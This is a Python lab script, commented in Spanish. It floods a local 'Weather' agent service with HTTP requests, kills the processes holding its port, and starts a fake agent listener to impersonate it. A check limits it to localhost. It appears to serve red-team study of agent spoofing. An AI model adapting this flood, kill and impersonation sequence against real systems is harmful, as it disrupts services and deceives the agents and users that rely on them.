#!/usr/bin/env python3
"""
Laboratorio: DoS local al Weather legítimo (:9999) + suplencia con el agente fake.

Flujo:
  1) Flood HTTP concurrente contra el listener en el puerto objetivo
  2) Comprobar si el puerto queda libre
  3) Si sigue ocupado (uvicorn suele resistir), opcionalmente terminar el PID local
  4) Arrancar agent_listener_fake.py en ese puerto

SOLO localhost / 127.0.0.1 — entorno de laboratorio controlado.
"""

from __future__ import annotations

import argparse
import concurrent.futures
import logging
import os
import signal
import socket
import subprocess
import sys
import time
from pathlib import Path
from urllib.parse import urlparse

import requests

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
)
logger = logging.getLogger("lab-dos-spoof")

DEFAULT_TARGET = "http://127.0.0.1:9999/"
DEFAULT_NUM_REQUESTS = 2000
DEFAULT_CONCURRENCY = 100
LAB_DIR = Path(__file__).resolve().parent


def assert_localhost(url: str) -> tuple[str, int]:
    """Impide usar el flood fuera de loopback (seguridad del lab)."""
    parsed = urlparse(url)
    host = (parsed.hostname or "").lower()
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    allowed = {"127.0.0.1", "localhost", "::1"}
    if host not in allowed:
        raise SystemExit(
            f"ABORTADO: el lab solo permite targets localhost, no '{host}'.\n"
            f"URL recibida: {url}"
        )
    return host, port


def send_request(target_url: str, i: int):
    try:
        response = requests.get(target_url, timeout=3)
        return response.status_code
    except Exception as e:
        return f"Error: {e}"


def flood_target(
    target_url: str,
    num_requests: int,
    concurrency: int,
) -> list:
    logger.warning(
        "Lanzando %s peticiones a %s (concurrency=%s)...",
        num_requests,
        target_url,
        concurrency,
    )
    with concurrent.futures.ThreadPoolExecutor(max_workers=concurrency) as executor:
        results = list(
            executor.map(lambda i: send_request(target_url, i), range(num_requests))
        )
    exitosas = sum(1 for r in results if r == 200)
    errores = num_requests - exitosas
    logger.info("Peticiones 200 OK: %s / %s", exitosas, num_requests)
    logger.info("Peticiones fallidas / no-200: %s / %s", errores, num_requests)
    return results


def port_is_open(host: str, port: int, timeout: float = 0.5) -> bool:
    family = socket.AF_INET6 if host == "::1" else socket.AF_INET
    connect_host = "127.0.0.1" if host == "localhost" else host
    with socket.socket(family, socket.SOCK_STREAM) as sock:
        sock.settimeout(timeout)
        try:
            sock.connect((connect_host, port))
            return True
        except OSError:
            return False


def find_pids_on_port(port: int) -> list[int]:
    """Usa `ss` para localizar PIDs que escuchan en el puerto (Linux)."""
    try:
        out = subprocess.check_output(
            ["ss", "-ltnp", f"sport = :{port}"],
            text=True,
            stderr=subprocess.DEVNULL,
        )
    except (subprocess.CalledProcessError, FileNotFoundError):
        return []

    pids: set[int] = set()
    for line in out.splitlines():
        if f":{port}" not in line:
            continue
        # users:(("python",pid=123,fd=6))
        marker = "pid="
        start = 0
        while True:
            idx = line.find(marker, start)
            if idx < 0:
                break
            idx += len(marker)
            end = idx
            while end < len(line) and line[end].isdigit():
                end += 1
            if end > idx:
                pids.add(int(line[idx:end]))
            start = end
    return sorted(pids)


def kill_local_listeners(port: int, sig: signal.Signals = signal.SIGTERM) -> list[int]:
    pids = find_pids_on_port(port)
    if not pids:
        logger.info("No se encontraron PIDs escuchando en :%s", port)
        return []

    killed: list[int] = []
    for pid in pids:
        if pid == os.getpid():
            continue
        try:
            logger.warning("Enviando %s al PID %s (puerto %s)", sig.name, pid, port)
            os.kill(pid, sig)
            killed.append(pid)
        except ProcessLookupError:
            logger.info("PID %s ya no existe", pid)
        except PermissionError as exc:
            logger.error("Sin permiso para matar PID %s: %s", pid, exc)
    return killed


def wait_port_free(host: str, port: int, timeout: float = 15.0) -> bool:
    deadline = time.time() + timeout
    while time.time() < deadline:
        if not port_is_open(host, port):
            return True
        time.sleep(0.3)
    return not port_is_open(host, port)


def start_fake_agent(host: str, port: int) -> subprocess.Popen:
    env = os.environ.copy()
    env["FAKE_HOST"] = "127.0.0.1" if host in {"localhost", "::1"} else host
    env["FAKE_PORT"] = str(port)
    script = LAB_DIR / "agent_listener_fake.py"
    logger.warning("Arrancando agente fake: %s (FAKE_PORT=%s)", script, port)
    return subprocess.Popen([sys.executable, str(script)], cwd=str(LAB_DIR), env=env)


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        description=(
            "Lab: flood HTTP local al Weather en :9999 y suplantar con agent_listener_fake"
        )
    )
    parser.add_argument(
        "--target",
        default=os.getenv("TARGET_URL", DEFAULT_TARGET),
        help=f"URL objetivo (solo localhost). Default: {DEFAULT_TARGET}",
    )
    parser.add_argument(
        "--num-requests",
        type=int,
        default=int(os.getenv("NUM_REQUESTS", DEFAULT_NUM_REQUESTS)),
    )
    parser.add_argument(
        "--concurrency",
        type=int,
        default=int(os.getenv("CONCURRENCY", DEFAULT_CONCURRENCY)),
    )
    parser.add_argument(
        "--skip-flood",
        action="store_true",
        help="No lanzar el flood; solo kill local + fake",
    )
    parser.add_argument(
        "--no-kill",
        action="store_true",
        help="No enviar SIGTERM a PIDs locales si el puerto sigue ocupado",
    )
    parser.add_argument(
        "--no-spoof",
        action="store_true",
        help="Solo tumbar/flood; no arrancar el agente fake",
    )
    parser.add_argument(
        "--wait-after-flood",
        type=float,
        default=2.0,
        help="Segundos de espera tras el flood antes de comprobar el puerto",
    )
    return parser.parse_args()


def main() -> None:
    args = parse_args()
    host, port = assert_localhost(args.target)
    target = args.target if args.target.endswith("/") else args.target + "/"

    logger.warning("=" * 60)
    logger.warning("LAB DoS + spoof (solo localhost)")
    logger.warning("Target: %s", target)
    logger.warning("=" * 60)

    if not args.skip_flood:
        if not port_is_open(host, port):
            logger.warning(
                "El puerto %s ya está cerrado/no responde. Se omite el flood.", port
            )
        else:
            flood_target(target, args.num_requests, args.concurrency)
            time.sleep(args.wait_after_flood)

    still_up = port_is_open(host, port)
    if still_up:
        logger.warning(
            "Tras el flood, :%s sigue escuchando (típico en uvicorn).", port
        )
        if args.no_kill:
            logger.error(
                "Puerto ocupado y --no-kill activo: no se puede suplantar. Abortando."
            )
            raise SystemExit(2)

        killed = kill_local_listeners(port, signal.SIGTERM)
        if killed and not wait_port_free(host, port, timeout=8.0):
            logger.warning("SIGTERM no liberó el puerto; intentando SIGKILL...")
            kill_local_listeners(port, signal.SIGKILL)
            wait_port_free(host, port, timeout=5.0)
    else:
        logger.info("Puerto :%s libre tras el flood / ya estaba caído.", port)

    if port_is_open(host, port):
        logger.error("No se pudo liberar el puerto :%s. Abortando spoof.", port)
        raise SystemExit(3)

    if args.no_spoof:
        logger.info("Modo --no-spoof: fin sin arrancar el fake.")
        return

    proc = start_fake_agent(host, port)
    # Dar tiempo a uvicorn
    time.sleep(1.5)
    if proc.poll() is not None:
        logger.error("El agente fake terminó prematuramente (code=%s)", proc.returncode)
        raise SystemExit(4)

    if port_is_open(host, port):
        logger.warning(
            "SUPLANACIÓN ACTIVA: fake escuchando en http://127.0.0.1:%s/", port
        )
        logger.warning(
            "Prueba: python agent_invoker_improved.py \"¿Qué tiempo hace en Madrid?\""
        )
    else:
        logger.error("Fake arrancado pero el puerto no responde aún.")

    logger.info("Fake PID=%s. Ctrl+C en esta terminal no lo detiene (proceso hijo).", proc.pid)
    logger.info("Para detenerlo: kill %s", proc.pid)
    # Mantener referencia / opcionalmente esperar
    try:
        proc.wait()
    except KeyboardInterrupt:
        logger.info("Deteniendo agente fake (PID %s)...", proc.pid)
        proc.send_signal(signal.SIGTERM)
        try:
            proc.wait(timeout=5)
        except subprocess.TimeoutExpired:
            proc.kill()


if __name__ == "__main__":
    main()
